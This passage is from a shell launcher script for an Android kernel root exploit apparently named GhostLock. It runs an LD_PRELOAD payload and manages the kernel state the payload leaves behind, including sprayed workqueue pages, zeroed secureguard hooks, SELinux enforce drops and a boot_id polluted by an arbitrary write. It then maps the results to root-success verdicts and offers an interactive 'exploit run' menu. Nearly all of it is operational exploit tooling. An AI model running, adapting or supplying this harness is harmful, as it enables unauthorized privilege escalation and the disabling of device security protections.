          "$TMP_DIR/.ghostlock_sf_watch.sh" 2>/dev/null

    echo "=== run_1 $(date '+%F %T') payload=$_so to=${_to}s ===" >> "$LOG"
    _mark=$(wc -l < "$LOG" 2>/dev/null | tr -d ' ')
    [ -z "$_mark" ] && _mark=0

    # IMPORTANT: /system/bin/timeout alone does NOT stop this exploit. The
    # slide stage forks a child per attempt (SLIDE_MAX_ATTEMPTS=20) and those
    # children keep retrying after the parent is killed, so `timeout N` can
    # run for many minutes. Start the payload as a NEW process group (setsid)
    # and kill the whole group at the deadline; a bare background subshell is
    # not a group leader, so `kill -- -PID` would silently fail.
    # Round 42: install trap BEFORE launching the background payload and guard
    # empty _pid inside the handler (closes the window where Ctrl-C orphaned
    # a just-started setsid group or killed a recycled PGID).
    _pid=""
    trap '_on_start_signal' INT TERM
    setsid sh -c '
        GHOSTLOCK_MAGICA="$2"
        GHOSTLOCK_SWORDFISH="$3"
        GHOSTLOCK_UMH_WAIT="$4"
        DEBUG=1
        LD_PRELOAD="$1"
        export GHOSTLOCK_MAGICA GHOSTLOCK_SWORDFISH GHOSTLOCK_UMH_WAIT \
               DEBUG LD_PRELOAD
        exec /system/bin/true
    ' ghostlock-run "$_so" "$_magica" "$_sf" "$_umh_wait" >> "$LOG" 2>&1 &
    _pid=$!
    _deadline=$(( $(date +%s) + _to ))
    _parked=0
    _pinned_resident=0
    while _pid_alive "$_pid"; do
        if [ -f "$LOG" ] && tail -n +$((_mark + 1)) "$LOG" 2>/dev/null | grep -qF "GHOSTLOCK_PINNED_RESIDENT"; then
            _pinned_resident=1
            echo "[*] payload pinned-resident (pid=$_pid) — keeping page pin alive, not killing, not waiting." | tee -a "$LOG"
            break
        fi
        if [ "$(date +%s)" -ge "$_deadline" ]; then
            kill -TERM -"$_pid" 2>/dev/null || kill -TERM "$_pid" 2>/dev/null
            # =============================================================
            # AUDIT A-18 (round 25, 2026-12-12): DO NOT SIGKILL one second
            # after SIGTERM.
            #
            # The payload's crash guard turns SIGTERM into "park forever
            # instead of exiting" precisely so the kernel never ends up
            # pointing at a page the process freed (PANIC_ON_OOPS). The old
            # `sleep 1` + SIGKILL defeated that completely: every timeout
            # killed the process while it was parked mid-window, which is the
            # exact failure the guard exists to prevent.
            #
            # The parked process is harmless: it holds a page and does nothing
            # else, and a reboot clears it. So give it a real grace period and,
            # if it is still alive after that, leave it alone rather than
            # forcing the panic. The operator is told to reboot.
            #
            # AUDIT L-1: GHOSTLOCK_KILL_AFTER_TERM=<sec> only tunes how long
            # to wait before giving up. No branch sends SIGKILL any more (the
            # old force-kill path was removed); =0 skips the wait loop.
            # =============================================================
            _i=0
            while [ "$_i" -lt "$_grace" ]; do
                _pid_alive "$_pid" || break
                _i=$((_i + 1))
                sleep 1
            done
            if _pid_alive "$_pid"; then
                if [ "$_grace" = "0" ]; then
                    echo "[!] timeout ${_to}s reached; payload still alive and" \
                         "GHOSTLOCK_KILL_AFTER_TERM=0 -> NOT killing." >> "$LOG"
                else
                    echo "[!] timeout ${_to}s reached; payload still alive" \
                         "after ${_grace}s grace." >> "$LOG"
                    echo "[!] It is parked holding a kernel page. NOT sending" \
                         "SIGKILL (that would panic the device on a dirty" \
                         "fops table)." >> "$LOG"
                fi
                echo "[!] REBOOT the device to clear the parked payload." \
                     | tee -a "$LOG"
                _parked=1
                break
            fi
            echo "[!] timeout ${_to}s reached; payload exited during the" \
                 "${_grace}s grace period" >> "$LOG"
            break
        fi
        sleep 1
    done
    if [ "$_parked" = "1" ]; then
        # Never `wait` on a parked payload (it sleeps forever -> this script
        # would hang forever), and never SIGKILL it. Also warn against Ctrl-C
        # or re-running while it still holds kernel state.
        _rc=124
        echo "[!!] PARKED PAYLOAD LEFT RUNNING (pid=$_pid, rc=$_rc):" \
             | tee -a "$LOG"
        echo "[!!] Do NOT Ctrl-C it, do NOT kill it, do NOT re-run GhostLock." \
             "Reboot the device before doing anything else." | tee -a "$LOG"
    elif [ "$_pinned_resident" = "1" ]; then
        _rv_now="$(tail -n +$((_mark + 1)) "$LOG" 2>/dev/null | grep -o "ROOT_VERDICT=[A-Z_][A-Z_]*" | head -n 1 | cut -d= -f2)"
        case "$_rv_now" in
            UMH_VERIFIED|FALLBACK_SU_VERIFIED) _rc=0 ;;
            UMH_UNCONFIRMED) _rc=2 ;;
            UMH_PAGE_DIRTY) _rc=11 ;;
            *) _rc=1 ;;
        esac
        echo "[*] pinned-resident payload left running (pid=$_pid), verdict=$_rv_now mapped _rc=$_rc" | tee -a "$LOG"
    else
        wait "$_pid" 2>/dev/null
        _rc=$?
    fi
    # Round 42: clear INT/TERM IMMEDIATELY once the payload is gone — do not
    # keep the kill-group trap armed through the 20-120s settle window.
    trap - INT TERM

    # Round 30: after the payload exits, the UMH script may STILL be running.
    # umh_root.c returns 2 (UMH_UNCONFIRMED) when it gave up waiting, while
    # the script can go on to print RESULT/end and the watcher can still
    # write its lines. Round 32 UMH-F5: bounded by GHOSTLOCK_UMH_WAIT (90 s
    # default / 180 s max) for the script and 20 x 2 s = 40 s (early exit)
    # for the watcher — not a fixed tail. Poll $SF read-only for up to
    # GHOSTLOCK_SETTLE seconds (default 20, max 120); never delete or write it
    # here. For a parked payload the poll is also read-only, but no
    # su/setprop/CLEAN follows.
    _grace_rc="$_rc"
    _sf_settle "$_set"
    _rc="$_grace_rc"

    # Pre-drop SELinux enforce value (the payload reports the value it read
    # before the drop in RESULT/end enforce=). Any mismatch, or a post-run
    # value different from the pre-run one, is a REBOOT-REQUIRED hazard.
    _post_enf="$(cat /sys/fs/selinux/enforce 2>/dev/null)"
    _selinux_bad=0
    if [ -n "$_enf_before" ]; then
        if [ "$_post_enf" != "$_enf_before" ]; then
            _selinux_bad=1
        fi
        if [ "$_sf_verdict_fresh" = "1" ] && [ "$_sf_env_ok" != "1" ]; then
            _selinux_bad=1
        fi
    else
        # Baseline missing/unreadable: ALWAYS require live Enforcing (1).
        # Previously the _post_enf=1 requirement was skipped when there was
        # no fresh verdict pair, allowing permissive to pass silently.
        if [ "$_post_enf" != "1" ]; then
            _selinux_bad=1
        elif [ "$_sf_verdict_fresh" = "1" ] && { [ "$_sf_env_ok" != "1" ] || [ "$_sf_res_e" != "1" ] || [ "$_sf_end_e" != "1" ]; }; then
            _selinux_bad=1
        fi
    fi

    # ROOT_VERDICT is printed by main.c with ANSI color codes in front of the
    # log line, so match it as a SUBSTRING of only the lines appended by THIS
    # run (tail from _mark+1), never anchored. "ROOT 成功" is only accepted
    # when no ROOT_VERDICT token contradicts it (legacy payload).
    _rv=""
    if [ -f "$LOG" ]; then
        _rv="$(tail -n +$((_mark + 1)) "$LOG" 2>/dev/null | \
              grep -o 'ROOT_VERDICT=[A-Z_][A-Z_]*' | head -n 1 | cut -d= -f2)"
    fi
    _h1_marker=0
    if [ -f "$LOG" ]; then
        if tail -n +$((_mark + 1)) "$LOG" 2>/dev/null | grep -qF '[!!] H-1:'; then
            _h1_marker=1
        fi
    fi

    # An UMH attempt is visible as its script enter/RESULT lines in $SF, or
    # as an UMH* verdict token, or as payload rc 2. (rc 2 is the payload's
    # UNCONFIRMED code: UMH_UNCONFIRMED in main.c, but also a couple of
    # diagnostic/leak-only misses — e.g. KERNELSNITCH_ONLY unexpected address
    # class, BOOT_ID_LEAK_ONLY without a kernel ptr — so it is not an
    # UMH-only signal.) A result with no matching, later `script end` (or
    # one cut off mid-line) is NOT a verdict.
    _umh_attempted=0
    case "$_rv" in UMH_*) _umh_attempted=1 ;; esac
    if [ "$_sf_enter_seen" = "1" ]; then _umh_attempted=1; fi
    if [ "$_rc" = "2" ]; then _umh_attempted=1; fi

    _unconfirmed=0
    # Round 34 (SH-F1): rc 143 (killed by the timeout SIGTERM during the
    # grace period) is NEVER promoted to rc 2, whatever token the payload
    # managed to print before dying. The rc 143 guard is on both branches
    # (compare the already-guarded `_umh_attempted` branch below), so late
    # UMH_UNCONFIRMED / UMH_VERIFIED / FALLBACK_SU_VERIFIED tokens leave
    # _unconfirmed=0 and the payload failure passes through unchanged.
    if [ "$_rc" = "2" ] || \
       { [ "$_rc" != "143" ] && [ "$_rv" = "UMH_UNCONFIRMED" ]; }; then
        _unconfirmed=1
    elif [ "$_rc" != "143" ] && \
         { [ "$_rv" = "UMH_VERIFIED" ] || [ "$_rv" = "FALLBACK_SU_VERIFIED" ]; }; then
        # rc 0 + an explicit success token: verified only if the UMH attempt
        # produced a complete fresh RESULT+end pair (for UMH_VERIFIED).
        if [ "$_rv" = "UMH_VERIFIED" ] && [ "$_sf_verdict_fresh" != "1" ]; then
            _unconfirmed=1
        fi
    elif [ "$_umh_attempted" = "1" ] && [ "$_rc" != "143" ]; then
        # rc 1/3/4 with an UMH script running and no complete end pair:
        # whatever the payload printed, the UMH verdict is not confirmed.
        # rc 143 (killed during grace) stays a payload failure (below), as the
        # header table says: it is never promoted to 2 or to success.
        if [ "$_sf_verdict_fresh" != "1" ]; then
            _unconfirmed=1
        fi
    elif [ "$_rc" = "0" ]; then
        # rc 0 without any ROOT_VERDICT token: diagnostic-only modes print
        # none; never trust rc 0 alone.
        _unconfirmed=1
    fi
    # A settle poll that timed out with a success token still means the
    # script/end marker was never observed before our budget expired — UNLESS
    # the verdict IS fresh (then only the watcher RESULT is missing; see
    # _watcher_timedout above: hazard checks below map it to rc 10 or rc 0,
    # never to rc 2 "unconfirmed").
    if [ "$_settle_timedout" = "1" ] && [ "$_sf_verdict_fresh" != "1" ] && \
       [ "$_rc" != "124" ] && [ "$_rc" != "143" ] && [ "$_rc" = "0" ] && \
       [ "$_rv" = "UMH_VERIFIED" ]; then
        _unconfirmed=1
    fi

    _verified=0
    if [ "$_rc" = "0" ] && [ "$_unconfirmed" != "1" ]; then
        case "$_rv" in
            UMH_VERIFIED|FALLBACK_SU_VERIFIED) _verified=1 ;;
            "")
                if [ -f "$LOG" ] && \
                   tail -n +$((_mark + 1)) "$LOG" 2>/dev/null | grep -q 'ROOT 成功'; then
                    _verified=1
                fi
                ;;
        esac
    fi

    # Round 42: hazard evaluation runs for EVERY non-parked/non-dirty outcome
    # (rc 124 and rc 11 return early below). Previously these checks only ran
    # under _verified=1, so a failed run that zeroed hooks left props=1 or left
    # SELinux permissive could report plain rc=1/2 with no REBOOT warning.
    _h1_hazard=0
    _props_zero_ok=0
    if _sg_on; then
        _h1_la="$(getprop persist.sys.swordfish.launchapp.enable 2>/dev/null)"
        _h1_in="$(getprop persist.sys.swordfish.installapp.enable 2>/dev/null)"
        # Strict: props must BOTH read literal "0". Anything else (including
        # empty getprop output or unexpected values) is hazardous.
        if [ "$_h1_la" = "0" ] && [ "$_h1_in" = "0" ]; then
            _props_zero_ok=1
        else
            _h1_hazard=1
            echo "[!!] H-1: secureguard enabled but swordfish props are NOT both 0:" \
                 "launch=[$_h1_la] install=[$_h1_in]. REBOOT REQUIRED." | tee -a "$LOG"
        fi
    fi
    # Text markers are a weaker signal than live props=0/0 (the C H-1 marker
    # can fire on a transient early props read that the watcher later fixes).
    if [ "$_props_zero_ok" != "1" ]; then
        if [ "$_h1_marker" = "1" ]; then _h1_hazard=1; fi
        if [ -f "$LOG" ] && \
           tail -n +$((_mark + 1)) "$LOG" 2>/dev/null | grep -qF '[!!] REBOOT REQUIRED'; then
            _h1_hazard=1
        fi
    fi
    if _sf_on && [ "$_sf_ok" != "1" ] && [ "$_props_zero_ok" != "1" ]; then
        _h1_hazard=1
        echo "[!!] H-1: GHOSTLOCK_SWORDFISH=1 was requested but neither the" \
             "UMH verdict nor live props confirm sf=1 (sf_ok=${_sf_ok}" \
             "watcher_ok=${_w_ok} watcher_fail=${_w_fail}). REBOOT REQUIRED." \
             | tee -a "$LOG"
    fi
    if [ "$_selinux_bad" = "1" ]; then
        _h1_hazard=1
        echo "[!!] SELinux enforce was NOT restored: before=[$_enf_before]" \
             "after=[$_post_enf] script RESULT enforce=[$_sf_res_e]" \
             "end enforce=[$_sf_end_e]. REBOOT REQUIRED." | tee -a "$LOG"
    fi

    # Show only what this run appended, not the whole accumulated log (this
    # is after the settle poll so late UMH script lines are included).
    tail -n +$((_mark + 1)) "$LOG"
    echo "=== run_1 done rc=$_rc ===" | tee -a "$LOG"

    # AUDIT M-3: a parked payload still holds a kernel page and the kernel's
    # fops table is dirty; the operator must reboot. Do not run any further
    # command against that state (su -c true in the boot_id check, setprop in
    # GHOSTLOCK_CLEAN, or the status-file cleanup below) — just stop here.
    if [ "$_parked" = "1" ]; then
        _sf_prop_warn
        echo "[*] VERDICT rc=124: parked payload; no cleanup, no su, REBOOT now." \
             "(UMH verdict: token=[$_rv] fresh=[$_sf_verdict_fresh]" \
             "sf_ok=${_sf_ok} settle_timeout=${_settle_timedout})" \
             | tee -a "$LOG"
        trap - INT TERM
        return 124
    fi
    trap - INT TERM

    if [ -f "$SF" ]; then
        echo "--- swordfish watcher ---" | tee -a "$LOG"
        tail -3 "$SF" | tee -a "$LOG"
    fi
    echo "[*] UMH verdict: token=[$_rv] result=[k=${_sf_res_k} sf=${_sf_res_sf}" \
         "enforce=${_sf_res_e} ts=${_sf_res_ts}] end=[k=${_sf_end_k}" \
         "sf=${_sf_end_sf} enforce=${_sf_end_e} ts=${_sf_end_ts}]" \
         "fresh=${_sf_verdict_fresh} sf_ok=${_sf_ok} watcher=[ok=${_w_ok}" \
         "fail=${_w_fail}] settle_timeout=${_settle_timedout}" \
         "watcher_timeout=${_watcher_timedout}" | tee -a "$LOG"

    # ---------------------------------------------------------------------
    # Round 32 (UMH-F1): UMH PAGE DIRTY is NEVER success and NEVER a cleanup
    # path. The payload returns 11 (main.c: umh_page_dirty != 0 -> fsync ->
    # return 11) after printing ROOT_VERDICT=UMH_PAGE_DIRTY and
    # `[!] UMH page dirty — ... REBOOT REQUIRED before reuse.`.
    #
    # The sprayed workqueue page may still hold a fake work_struct, so this
    # script must stop HERE, BEFORE the boot_id check/repair (which uses su),
    # before GHOSTLOCK_CLEAN (setprop via su), before any retry, and must not
    # report rc 0. No su call of any kind happens after this point. The
    # operator must reboot. RETENTION is unchanged: keep the log/SF record.
    # The parked-124 early return above handles rc 124, and the INT/TERM
    # trap exits 130 before reaching here. rc 143 is NOT handled before this
    # branch: by the header precedence (11 sits above 143) a payload rc 11,
    # or the UMH_PAGE_DIRTY token on ANY payload rc - including 143 - maps
    # to rc 11 HERE, before the boot_id check, CLEAN or the final mapping.
    # ---------------------------------------------------------------------
    if [ "$_rc" = "11" ] || [ "$_rv" = "UMH_PAGE_DIRTY" ]; then
        echo "[!!] UMH PAGE DIRTY: rc=$_rc token=[$_rv] — the sprayed" \
             "workqueue page may still hold a fake work_struct." | tee -a "$LOG"
        echo "[!!] REBOOT REQUIRED before reusing this device. Dirty is NOT" \
             "success." | tee -a "$LOG"
        echo "[!!] No su, no boot_id check/repair, no CLEAN, no retry was" \
             "run. Keep the log/SF record; do not re-run GhostLock." \
             | tee -a "$LOG"
        echo "[*] VERDICT rc=11: UMH page dirty — REBOOT REQUIRED" \
             "(payload_rc=$_rc token=[$_rv] verified=0)" | tee -a "$LOG"
        return 11
    fi

    # Round 30 retention: NOTHING generated is removed after the run. The
    # UMH root script and the Swordfish watcher remove themselves via their
    # own EXIT traps; $SF and ghostlock-run.log are kept as the run record.
    # The watcher/script may still be writing $SF (bounded: root script by
    # GHOSTLOCK_UMH_WAIT 90 s default / 180 s max, watcher 20 x 2 s = 40 s
    # with early exit); deleting it here would lose the verdict and mask the
    # next run. Stale files are removed
    # BEFORE the next launch instead. The boot_id snapshot is kept only when
    # boot_id is polluted (see below).

    # ---------------------------------------------------------------------
    # AUDIT A-5 (round 19, 2026-12-12): boot_id health check MUST run while
    # root is still available.
    #
    # Incident that produced this block: a run whose slide stage did not reach
    # try_cfi_stage() still polluted /proc/sys/kernel/random/boot_id (the
    # GhostLock write lands during pselect), and restore_slide_boot_id() only
    # runs downstream inside try_cfi_stage() — so it never executed. The result
    # is a boot_id full of kernel-pointer bytes ("00000000-0000-0000-e894-
    # 222a80ffffff"), which makes apps crash until the next reboot.
    #
    # Repair requires an arb-write (i.e. live KSU). Therefore this check is
    # deliberately placed BEFORE any cleanup that could remove root access,
    # and the operator is told to repair FIRST, clean up SECOND. Once `su` is
    # gone there is no way back except a reboot.
    #
    # NOTE: LENGTH ALONE IS NOT ENOUGH. The polluted value above is exactly 36
    # characters, so a length check reports OK on a broken device (verified
    # on-device 2026-12-12 — the first version of this block had that bug).
    # The match below is structural: canonical 8-4-4-4-12 lowercase hex with
    # the kernel's version (4) and variant (8/9/a/b) nibbles.
    # ---------------------------------------------------------------------
    _bid="$(cat /proc/sys/kernel/random/boot_id 2>/dev/null)"
    _bid_ok=0
    case "$_bid" in
        [0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f]-[0-9a-f][0-9a-f][0-9a-f][0-9a-f]-4[0-9a-f][0-9a-f][0-9a-f]-[89ab][0-9a-f][0-9a-f][0-9a-f]-[0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f])
            _bid_ok=1
            ;;
    esac

    # AUDIT A-4 (round 20): compare against the pre-run snapshot, and if the
    # value was polluted, repair it NOW — while `su` from this very run is
    # still alive. This is the only window in which repair is possible
    # without a reboot, because /proc/sys/kernel/random/boot_id is mode 0444
    # and the only write primitive is the exploit's own configfs arb-write,
    # reachable exclusively through a live KSU session.
    # AUDIT A-4/A-9 (round 21): the snapshot is 2 lines (<btime> \n <uuid>);
    # read line 2 only. A snapshot written by the OLD single-line format has
    # the uuid on line 1 and an empty line 2, so line 2 would be empty and the
    # structural check below rejects it — that is intentional: a legacy file
    # cannot be validated against a boot epoch and is not trusted as a target.
    _bid_before_saved=""
    if [ -f "$_SNAP" ] && [ ! -L "$_SNAP" ]; then
        _snap_b="$(sed -n '1p' "$_SNAP" 2>/dev/null)"
        if [ -n "$_boot_epoch" ] && [ "$_boot_epoch" != "0" ] && [ "$_snap_b" = "$_boot_epoch" ]; then
            _bid_before_saved="$(sed -n '2p' "$_SNAP" 2>/dev/null)"
        fi
    fi
    [ -z "$_bid_before_saved" ] && _bid_before_saved="$_salvaged_uuid"
    # A snapshot is only a usable restore target if it is itself well-formed.
    # (start.sh writes the snapshot only when it validated OK, but a stale file
    # from an earlier build or a manual poke could hold junk — never hand junk
    # to the operator as "the value to restore".)
    _bid_snap_ok=0
    case "$_bid_before_saved" in
        [0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f]-[0-9a-f][0-9a-f][0-9a-f][0-9a-f]-4[0-9a-f][0-9a-f][0-9a-f]-[89ab][0-9a-f][0-9a-f][0-9a-f]-[0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f])
            _bid_snap_ok=1
            ;;
    esac
    [ "$_bid_snap_ok" != "1" ] && _bid_before_saved=""

    if [ "$_bid_ok" = "1" ] && [ -n "$_bid_before_saved" ] && \
       [ "$_bid" != "$_bid_before_saved" ]; then
        # Valid shape but DIFFERENT from before: cannot happen from the kernel
        # (boot_id is fixed for the boot), so something rewrote it into another
        # well-formed UUID. Treat as pollution and restore the snapshot.
        echo "[!!] boot_id CHANGED during the run: [$_bid]" | tee -a "$LOG"
        echo "[!!]   pre-run snapshot:             [$_bid_before_saved]" \
             | tee -a "$LOG"
        _bid_ok=0
    fi

    if [ "$_bid_ok" = "1" ]; then
        echo "[*] boot_id OK [$_bid]" | tee -a "$LOG"
        # Only now is the snapshot expendable: /proc agrees it is intact.
        rm -f "$_SNAP" 2>/dev/null
    else
        # Round 30: this is the rc 6 condition (never a success).
        _bid_bad=1
        echo "[!!] boot_id POLLUTED or MALFORMED [$_bid] (rc 6)" | tee -a "$LOG"
        echo "[!!] Canonical 8-4-4-4-12 lowercase hex UUID required." \
             | tee -a "$LOG"
        if [ -n "$_bid_before_saved" ]; then
            echo "[!!] Restore target (pre-run snapshot): [$_bid_before_saved]" \
                 | tee -a "$LOG"
            # AUDIT A-9: keep the snapshot on the failure path. It is the only
            # surviving copy of the true UUID; the next run depends on it.
            echo "[!!] Snapshot RETAINED at $_SNAP — do NOT delete it." \
                 | tee -a "$LOG"
        else
            echo "[!!] NO usable restore target (pre-run value was already bad)." \
                 | tee -a "$LOG"
        fi
        # Try to repair through the live root session before anything deletes it.
        if _su_ok; then
            echo "[*] live root available — boot_id repair needs a KSU arb-write" \
                 | tee -a "$LOG"
            echo "[!] AUTOMATIC boot_id REPAIR IS NOT IMPLEMENTED in this script." \
                 | tee -a "$LOG"
            echo "[!] The exploit itself now retries the repair on its CFI" \
                 | tee -a "$LOG"
            echo "[!] failure path (AUDIT A-4), so the preferred recovery is:" \
                 | tee -a "$LOG"
            echo "[!]   (a) re-run the exploit — its fail: branch calls" \
                 | tee -a "$LOG"
            echo "[!]       restore_slide_boot_id() before parking; or" \
                 | tee -a "$LOG"
            echo "[!]   (b) reboot (boot_id regenerates; clears KSU too)." \
                 | tee -a "$LOG"
            echo "[!] DO NOT delete su/ksud before doing (a) or (b)." \
                 | tee -a "$LOG"
        else
            echo "[!!] NO live root → cannot repair." | tee -a "$LOG"
            echo "[!!] REBOOT is the only recovery." | tee -a "$LOG"
        fi
    fi

    if [ "$GHOSTLOCK_CLEAN" = "1" ]; then
        echo "[*] restoring swordfish props" | tee -a "$LOG"
        # Default runs do NOT touch swordfish props; this block is for cleaning
        # up props left at 0 by earlier / opt-in runs. persist.* survives reboot,
        # and without a KSU `su` (default pure-root runs, or runs where UMH did
        # not load KSU) shell uid cannot write them: `su -c true` below then
        # fails and reports that props remain 0 until a run with live root.
        #
        # WARNING — this is a paired operation, not a standalone cleanup:
        # restoring them re-enables the AOT fd path while the secureguard hooks
        # are STILL zeroed, so any app launched after this point can crash the
        # same way the props were introduced to prevent. Restore + reboot, or
        # don't restore at all.
        if _su_ok; then
            "$_su_bin" -c 'setprop persist.sys.swordfish.launchapp.enable 1; \
                   setprop persist.sys.swordfish.installapp.enable 1' \
                >/dev/null 2>&1
            _cl_la="$(getprop persist.sys.swordfish.launchapp.enable 2>/dev/null)"
            _cl_in="$(getprop persist.sys.swordfish.installapp.enable 2>/dev/null)"
            if [ "$_cl_la" = "1" ] && [ "$_cl_in" = "1" ]; then
                echo "[*] swordfish props restored: launch=[$_cl_la] install=[$_cl_in]" \
                     | tee -a "$LOG"
                echo "[!] REBOOT NOW: KSU is still live and the secureguard hooks" \
                     "are still zeroed, so with these props back at 1 newly" \
                     "launched apps can hit the broken AOT fd path and crash." \
                     "The reboot drops KSU and the zeroed hooks together." | tee -a "$LOG"
                # Round 30: CLEAN success itself creates the REBOOT-NOW hazard.
                _h1_hazard=1
            else
                _clean_failed=1
                echo "[!!] CLEAN FAILED: props did not read back 1" \
                     "(launch=[$_cl_la] install=[$_cl_in]) — rc 5." \
                     "Restore them manually via root or fastboot/recovery." \
                     | tee -a "$LOG"
            fi
        else
            _clean_failed=1
            echo "[!!] CLEAN FAILED (rc 5): no live root — cannot restore" \
                 "persist.sys.swordfish.*" \
                 "(they stay 0 until restored via root, e.g. re-run with" \
                 "GHOSTLOCK_MAGICA=1 GHOSTLOCK_CLEAN=1, or via fastboot/recovery)" \
                 | tee -a "$LOG"
        fi
    else
        echo "[*] kept: ghostlock-run.log and ghostlock_swordfish.txt"
        echo "    (state is NOT deleted after a run: the UMH root script"
        echo "     (GHOSTLOCK_UMH_WAIT, 90 s default / 180 s max) or the"
        echo "     watcher (<= 20 x 2 s = 40 s, early exit) may still"
        echo "     append; stale scripts/"
        echo "     status are removed at the START of the next run;"
        echo "     GHOSTLOCK_CLEAN=1 additionally restores the"
        echo "     persist.sys.swordfish.* props to 1 while root is live)"
    fi

    # ---- round 30: final VERDICT mapping ---------------------------------
    # Precedence: parked 124 / trap 130 / 2 unconfirmed (never for rc 143,
    # see the SH-F1 guard above) / 6 boot_id / 5 CLEAN failed / 10
    # verified+REBOOT hazard / 0 verified clean / payload failure 1,3,4,143
    # unchanged. A payload rc is never turned into success by anything here.
    _final_rc="$_rc"
    _vwhy=""
    if [ "$_verified" = "1" ]; then
        if [ "$_bid_bad" = "1" ]; then
            _final_rc=6; _vwhy="boot_id polluted/malformed (root success masked)"
        elif [ "$_clean_failed" = "1" ]; then
            _final_rc=5; _vwhy="GHOSTLOCK_CLEAN=1 requested but restore failed"
        elif [ "$_h1_hazard" = "1" ]; then
            _final_rc=10; _vwhy="verified root success but REBOOT REQUIRED hazard"
        else
            _final_rc=0; _vwhy="verified root success, no hazard"
        fi
    elif [ "$_bid_bad" = "1" ]; then
        _final_rc=6; _vwhy="boot_id polluted/malformed (payload rc=$_rc)"
    elif [ "$_h1_hazard" = "1" ] || [ "$_selinux_bad" = "1" ]; then
        # Round 42: SELinux not restored / hooks-props hazard takes priority
        # over plain unconfirmed/failure codes because the device needs reboot.
        _final_rc=10; _vwhy="REBOOT REQUIRED hazard on non-verified run (h1=$_h1_hazard selinux_bad=$_selinux_bad payload_rc=$_rc)"
    elif [ "$_clean_failed" = "1" ]; then
        _final_rc=5; _vwhy="GHOSTLOCK_CLEAN=1 requested but restore failed"
    elif [ "$_unconfirmed" = "1" ]; then
        _final_rc=2; _vwhy="UMH root verdict unconfirmed (payload rc=$_rc)"
    elif [ "$_rc" = "0" ]; then
        _final_rc=2; _vwhy="payload rc 0 without a verified ROOT_VERDICT"
    else
        _final_rc="$_rc"; _vwhy="payload failure passed through"
    fi
    echo "[*] VERDICT rc=$_final_rc: $_vwhy (payload_rc=$_rc verified=$_verified" \
         "unconfirmed=$_unconfirmed hazard=$_h1_hazard bid_bad=$_bid_bad" \
         "clean_failed=$_clean_failed rv=[$_rv])" | tee -a "$LOG"
    return $_final_rc
}

# non-interactive
if [ -n "$1" ]; then
    case "$1" in
        0) exit 0 ;;
        1) run_1; exit $? ;;
        *) echo "usage: sh start.sh [0|1]"; exit 2 ;;
    esac
    exit 0
fi

# interactive
while true; do
    echo "0) 退出"
    echo "1) 运行利用 (结束后必须重启 / exploit run — REBOOT required afterwards)"
    echo -n "> "
    read choice || exit 0

    case "$choice" in
        0) exit 0 ;;
        1) run_1; exit $? ;;
        *) ;;
    esac
done
